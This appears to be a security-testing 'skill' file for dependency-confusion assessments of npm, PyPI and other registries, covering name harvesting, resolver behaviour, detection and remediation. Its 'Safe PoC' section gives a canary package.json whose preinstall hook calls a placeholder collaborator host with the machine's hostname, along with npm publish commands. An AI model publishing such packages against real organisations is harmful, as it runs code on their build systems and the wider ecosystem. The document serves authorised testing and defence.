---
name: godmode-dependency-confusion
description: "Dependency-confusion / namespace-substitution testing for authorized assessments across npm, PyPI, NuGet, Maven, and RubyGems: detect internal/private package names leaked in source, lockfiles, CI logs, error messages, and source maps; understand the registry-routing (npm) and multi-index version-confusion (pip) root causes; and run a SAFE, coordinated proof-of-concept using a benign non-malicious canary (DNS/HTTP beacon only) published with program authorization. Remediation-heavy: scoped namespaces, private-registry pinning, hash-locked lockfiles, and resolver hardening. Awareness of worm-driven abuse (Shai-Hulud npm worm). Load when you find references to internal packages or are assessing how an org pulls dependencies. Based on Alex Birsan's research."
version: "1.2.0"
last_verified: "2026-12-25"
category: supply-chain
surface: "Package registries (npm, PyPI, NuGet, Maven, RubyGems)"
severity: high
difficulty: intermediate
triggers:
  - "dependency confusion"
  - "namespace confusion"
  - "internal package name leak"
  - "version confusion attack"
  - "private package shadowing"
  - "npm scope takeover"
  - "pypi internal package"
  - "supply chain namespace"
tags:
  - supply-chain
  - dependency-confusion
  - npm
  - pypi
  - registries
mitre:
  - T1195.002
  - T1574
cwe:
  - CWE-427
  - CWE-829
  - CWE-1357
owasp:
  - "A08:2021"
  - "CICD-SEC-3"
capec:
  - CAPEC-538
tools:
  - confused
  - snync
  - trufflehog
  - npm
  - pip
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-supply-chain
  - godmode-cicd-secrets
  - godmode-asset-discovery
authorization: required
sources:
  - title: "Alex Birsan — Dependency Confusion: How I Hacked Into Apple, Microsoft and Dozens of Other Companies"
    url: "https://medium.com/@alex.birsan/dependency-confusion-4a5d60fec610"
    date: "2021-02"
    kind: research
  - title: "Microsoft — 3 Ways to Mitigate Risk When Using Private Package Feeds (white paper)"
    url: "https://azure.microsoft.com/en-us/resources/3-ways-to-mitigate-risk-using-private-package-feeds/"
    date: "2021-02"
    kind: standard
  - title: "visma-prodsec/confused — dependency confusion detection tool"
    url: "https://github.com/visma-prodsec/confused"
    kind: tool
  - title: "Snyk — snync: dependency confusion prevention / detection"
    url: "https://github.com/snyk-labs/snync"
    kind: tool
  - title: "GitHub npm docs — scopes & private packages"
    url: "https://docs.npmjs.com/cli/v10/using-npm/scope"
    kind: docs
  - title: "OWASP Top 10 CI/CD Security Risks (CICD-SEC-3 Dependency Chain Abuse)"
    url: "https://owasp.org/www-project-top-10-ci-cd-security-risks/"
    kind: standard
  - title: "Unit 42 — Shai-Hulud npm supply-chain worm (self-replicating, install-script driven)"
    url: "https://unit42.paloaltonetworks.com/npm-supply-chain-attack/"
    date: "2025-11"
    kind: research
  - title: "OSV-Scanner — malicious-package (GHSA/MAL) advisories"
    url: "https://github.com/google/osv-scanner"
    kind: tool
---

# Dependency Confusion — Namespace Substitution (Safe-PoC Methodology)

Dependency confusion (Alex Birsan, 2021) abuses how package managers resolve a name across **multiple sources**. If a build references an internal package name that is *not* registered on the public registry, an attacker who publishes a public package with that exact name can get the build to fetch and execute the public (attacker) code instead of the internal one. (In npm this is because the unscoped name routes to the public registry; in pip, `--extra-index-url` additionally picks the highest version across indexes, so a large version wins.) Birsan used this against 35+ major companies for $130k+ in bounties, all authorized. The technique is high-impact and *easy to get wrong ethically*: the entire discipline here is doing it **safely and coordinated**.

> **Authorization:** Publishing to a public registry affects everyone who might install that name, not just your target. Only publish a PoC package when it is explicitly authorized by the program/client, is strictly benign (a passive DNS/HTTP beacon, no data collection beyond proof-of-execution, no persistence), uses a name the client confirms is theirs, and is coordinated so it can be removed immediately. If in doubt, prove the *leak* and *resolver behavior* without publishing. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Find internal package names** leaked in source, lockfiles, CI logs, errors, or JS source maps.
2. **Confirm they are unregistered** (or claimable) on the relevant public registry.
3. **Confirm resolver behavior** — does the build actually reach the public registry for these names? (Often you can prove this without publishing.)
4. **If authorized, publish a benign canary** (for pip/proxy cases at a higher version; for npm, on the unscoped/unmapped name) and wait for a coordinated callback.
5. **Prove impact with the callback metadata only**, then yank the package and report remediation.

---

## Reconnaissance — finding internal package names

The vulnerability starts with a **leaked internal name**. Harvest from everywhere code and build output appear:

```bash
# JavaScript / npm
#  - package.json "dependencies"/"devDependencies" with unscoped internal-looking names
#  - webpack source maps (*.js.map) on the public site often list internal modules
#  - .npmrc pointing at a private registry (names assumed internal)
grep -rEn '"@?[a-z0-9._-]+/?[a-z0-9._-]+": *"' package.json package-lock.json yarn.lock
curl -s https://<target>/static/app.js.map | jq -r '.sources[]' | grep -i node_modules | sort -u

# Python / PyPI
#  - requirements.txt / pyproject.toml / Pipfile with internal names
#  - pip.conf / --extra-index-url to a private index
grep -rEn '^[a-zA-Z0-9._-]+' requirements*.txt; cat pip.conf ~/.pip/pip.conf 2>/dev/null

# Other ecosystems
#  - NuGet: packages.config / *.csproj PackageReference + nuget.config feeds
#  - Maven/Gradle: pom.xml groupId/artifactId, build.gradle, internal repositories{}
#  - RubyGems: Gemfile source blocks + internal gem names

# CI logs, errors, and public repos
trufflehog git file://. --results=verified          # also surfaces registry URLs/names
# Search GitHub/public code for the org's internal scope/prefix, CI logs for "404 Not Found" on a name
```

Then check public availability (does **not** require publishing):

```bash
# Is the name unregistered on the public registry? (claimable = vulnerable)
npm view <internal-name>            # 404 => not on npmjs.org
curl -s -o /dev/null -w '%{http_code}\n' https://pypi.org/pypi/<internal-name>/json  # 404 => claimable
# Automated across a manifest:
confused -l npm package.json        # flags names not found on the public registry
confused -l pip requirements.txt
snync                               # Snyk's detector for confusable deps
```

---

## Root Cause — why resolution goes wrong

Two resolver behaviors make this work; know which applies before claiming exploitability — they differ per ecosystem:

- **Registry routing (npm's actual mechanism).** npm resolves each name against a **single** registry: the scope's registry if an `@scope:registry=` mapping exists in `.npmrc`, otherwise the default `registry=` (public by default). npm does **not** query several registries and compare versions. Confusion arises when an **unscoped** internal name (or a scope with no `@scope:registry` mapping) resolves against the public registry — the internal name isn't there, so the attacker's public package of that name is what npm fetches. Fix by scoping internal packages and binding the scope to the private registry (`@org:registry=https://private` in `.npmrc`). A publishing attacker still just needs the real internal version range to be satisfiable; an inflated version is not what makes npm cross registries.
- **Multi-index version confusion (pip and merged/proxy registries).** pip's `--extra-index-url` queries **all** configured indexes for a name and installs the **highest** version found, so publishing the internal name publicly at a huge version (e.g. `99.99.99`) beats the private one. The same "highest across upstreams" behavior can appear in a virtual/proxy registry (Artifactory/Nexus) that merges a public upstream with the local feed. This cross-source highest-version rule is a pip/proxy property, **not** vanilla npm's.

Ecosystem specifics:

| Ecosystem | Why vulnerable | Hardening that fixes it |
|---|---|---|
| **npm** | an unscoped name (or a scope with no `@scope:registry` mapping) resolves against the default/public registry — not a cross-registry version race | **scopes** (`@org/pkg`) bound to the private registry via `@org:registry=` in `.npmrc` |
| **PyPI/pip** | `--extra-index-url` searches *all* indexes, picks highest version | `--index-url` (single) or hash-pinned lockfile; `--require-hashes` |
| **NuGet** | package sources searched together | package source mapping (pin name patterns to a feed) |
| **Maven/Gradle** | repository order / mirror config | lock to internal repo; don't add public for internal groupIds |
| **RubyGems** | multiple `source` blocks | per-gem `source:` scoping in the Gemfile |

---

## Command Arsenal

The recon above covers the common path. The **full, copy-paste arsenal** — full per-ecosystem internal-name harvesting (npm/Yarn/pnpm, PyPI/Poetry/Pipenv, NuGet, Maven/Gradle, RubyGems, Go, Cargo, Composer), claimability checks against each public registry, resolver-config inspection that proves public fallback, and automated detection (`confused`, `snync`, `osv-scanner`) — is in [`arsenal.md`](arsenal.md). **It is detection-only**: no live malicious-publishing recipes; any active proof uses a benign, authorized, short-lived canary on a confirmed-internal name (see below). Load it when mapping how an org resolves dependencies.

Minimum high-signal set:
```bash
# harvest candidate internal names + prove claimability (no publishing)
grep -rhoE '"@?[a-z0-9._-]+/?[a-z0-9._-]+":' package.json 2>/dev/null | tr -d '":'
confused -l npm package.json; confused -l pip requirements.txt            # flags names not on public registry
npm view <name> 2>&1 | head -1                                            # 'npm error 404' = claimable
curl -s -o /dev/null -w '%{http_code}\n' https://pypi.org/pypi/<name>/json # 404 = claimable
# prove the resolver would fall back to public (the exploitability condition)
cat .npmrc pip.conf; grep -rE 'extra-index-url|registry=' . 2>/dev/null
```

## Safe PoC — the only acceptable active test

If (and only if) publishing is explicitly authorized, scoped to a confirmed-internal name, and coordinated:

```jsonc
// package.json for the canary — BENIGN beacon only (npm routes the unscoped name to public; a high version is not required for npm)
{
  "name": "<confirmed-internal-name>",
  "version": "99.99.99",
  "description": "Authorized security test canary — contact security@<client>",
  "scripts": {
    // Proof-of-execution ONLY: a passive callback with non-sensitive metadata.
    // NO file reads, NO env exfil, NO persistence, NO network beyond the beacon.
    "preinstall": "node -e \"require('https').get('https://<your-collab>.oast.site/dc?h='+require('os').hostname())\""
  }
}
```

```bash
# Publish, then WAIT for the org's build/dev to pull it (coordinated window)
npm publish --access public         # authorized canary name only
# Monitor your collaborator for callbacks: hostname + timestamp = proof the build resolved YOUR package
# IMMEDIATELY after proof: deprecate + unpublish, notify the client
npm deprecate <name>@99.99.99 "security test complete — do not use"
npm unpublish <name>@99.99.99
```

**PoC rules (non-negotiable):** benign beacon only (hostname/timestamp, no secrets, no file/env reads); a clearly-labeled description with a contact; publish for the shortest possible window; remove immediately after proof; never reuse the name for anything else; document the exact name, registry, and the callback as evidence. Prefer proving the *leak + claimability + resolver fallback* without publishing when the program won't authorize a live package.

## Current Techniques & Recent CVEs

| Date | Technique | Applies to | Notes / Source |
|---|---|---|---|
| 2021-02 | **Dependency confusion** — public name shadows unregistered internal name | npm, PyPI, RubyGems (+ NuGet/Maven variants) | Birsan; 35+ orgs, authorized |
| 2021-02 | **Version confusion** — higher public version beats the internal one even when the name exists | pip `--extra-index-url` (and merged/proxy registries); not vanilla npm | Birsan; Microsoft white paper |
| ongoing | **Source-map / CI-log name leakage** feeds target discovery | SPA builds, verbose CI, public repos | webpack `.js.map` `sources[]`, 404s in logs |
| ongoing | **Scope/namespace squatting** — register an org's public scope/prefix before they do | npm scopes, PyPI prefixes | register-and-hold defense recommended |
| ongoing | **Registry defenses** — many registries now flag/limit mass dependency-confusion publishes | npm/PyPI abuse detection | coordinate to avoid takedowns/noise |
| 2025-09/11 | **Shai-Hulud npm worm** — self-replicating malicious packages via install scripts; shows how a single confusable/claimed name becomes mass compromise (worm + credential theft) | npm ecosystem | Why claimable internal names matter at scale; Unit 42 / Trend Micro — detection, not a publishing recipe |

## Proving Impact (Safe PoC)

- **Callback metadata is the whole proof.** A single beacon carrying the build host's name + timestamp proves your package was resolved and its install hook ran — that's the finding.
- **No data, ever.** Do not collect environment variables, files, tokens, or user data even if the hook *could* — that converts a PoC into a real compromise of the client (and possibly third parties).
- **Leak-only proof when unpublished.** If you can't publish, the evidence chain is: internal name + where it leaked + public registry 404 (claimable) + the resolver config (`.npmrc`/`--extra-index-url`) showing public fallback.
- **Tear down.** Deprecate/unpublish immediately; confirm removal; include timestamps in the report.

## Detection / Defender View

- **Registry/CI telemetry:** a dependency named like an internal package suddenly resolving from the *public* registry; a public version far higher than the internal baseline; `preinstall`/`postinstall` on an internal-named package making outbound connections.
- **Build logs:** install pulling a name that should be private; checksum/integrity mismatch vs. the lockfile; new transitive source for a known-internal name.
- **Network:** build hosts beaconing to unknown domains during `npm ci`/`pip install`.
- **Hunt:** monitor public registries for your org's internal names/scopes being registered by outsiders (many orgs defensively register their scope and internal names as placeholders); diff resolved sources over time via SBOM; feed OSV/GHSA **MAL** (malicious-package) advisories continuously — worm-driven campaigns (Shai-Hulud) turn one claimed name into cascading compromise, so a newly-claimed internal name is an incident, not a backlog item.

## Remediation

- **Scope/namespace all internal packages** and bind the scope to the private registry (npm `@org/*` → private; NuGet package source mapping; per-gem `source:`; Maven internal `groupId` only in the internal repo).
- **Single source of truth per name.** Don't use `--extra-index-url` (searches all indexes) — use one `--index-url` with an internal proxy that *mirrors* public, so resolution never races public vs. private.
- **Hash-pinned lockfiles, verified in CI.** `package-lock.json`/`yarn.lock` with integrity hashes; pip `--require-hashes`; fail builds on mismatch.
- **Defensively register** your internal names/scopes as empty placeholders on public registries so no one else can claim them.
- **Disable install scripts in CI** (`npm ci --ignore-scripts`) and review them.
- **Route all public pulls through a vetting proxy** (Artifactory/Nexus/Azure Artifacts upstream) with dependency-confusion protection and malicious-package scanning.
- **Verify** with `confused`/`snync` in CI to catch newly-leaked confusable names.

## Engagement Cheatsheet

```bash
# 1. Harvest internal names
grep -rEn '"[a-z0-9._-]+":' package.json; curl -s https://<t>/static/app.js.map | jq -r '.sources[]'
confused -l npm package.json; confused -l pip requirements.txt
# 2. Claimability
npm view <name>  (404?) ; curl -s -o /dev/null -w '%{http_code}' https://pypi.org/pypi/<name>/json
# 3. Resolver check: .npmrc / --extra-index-url shows public fallback?
# 4. If AUTHORIZED: publish benign canary @99.99.99 (hostname beacon), await callback, then unpublish
# 5. Evidence = leak location + 404 + resolver config (+ callback); remediate with scoping + single index + hashes
```

## Pitfalls & OPSEC

- **The ethical line is the technique.** Publishing anything but a benign, authorized, short-lived canary — or collecting any real data — turns a PoC into an attack on the client and the public ecosystem. Don't.
- A name existing privately does **not** make the org safe — version confusion can still beat it; check highest-version behavior.
- Scoped npm names (`@org/pkg`) bound to a private registry are generally **not** confusable — don't report scoped-and-bound deps as vulnerable.
- `--extra-index-url` is the classic pip footgun (searches all indexes); `--index-url` alone is not.
- Public registries increasingly detect/limit mass dependency-confusion publishing and may take your package down or flag your account — coordinate and keep the window tiny.
- Internal names are **not secrets** and leak everywhere; the fix is scoping + single-source resolution + hashes, not hiding the names.
- Always deprecate/unpublish the canary and confirm removal; a forgotten canary is a liability.

## Key References

- CWE-427 (uncontrolled search path), CWE-829, CWE-1357; OWASP A08:2021; OWASP CI/CD Top 10 CICD-SEC-3; CAPEC-538; ATT&CK T1195.002, T1574.
- Alex Birsan — Dependency Confusion (original research, 2021) — https://medium.com/@alex.birsan/dependency-confusion-4a5d60fec610
- Microsoft — 3 Ways to Mitigate Risk Using Private Package Feeds — https://azure.microsoft.com/en-us/resources/3-ways-to-mitigate-risk-using-private-package-feeds/
- npm scopes & private packages — https://docs.npmjs.com/cli/v10/using-npm/scope
- OWASP Top 10 CI/CD Security Risks — https://owasp.org/www-project-top-10-ci-cd-security-risks/
- Unit 42 — Shai-Hulud npm worm — https://unit42.paloaltonetworks.com/npm-supply-chain-attack/
- Tools: confused https://github.com/visma-prodsec/confused · snync https://github.com/snyk-labs/snync · osv-scanner https://github.com/google/osv-scanner
- Companion file in this skill: [`arsenal.md`](arsenal.md) (full per-ecosystem internal-name detection + claimability + resolver-config checks; detection-only).
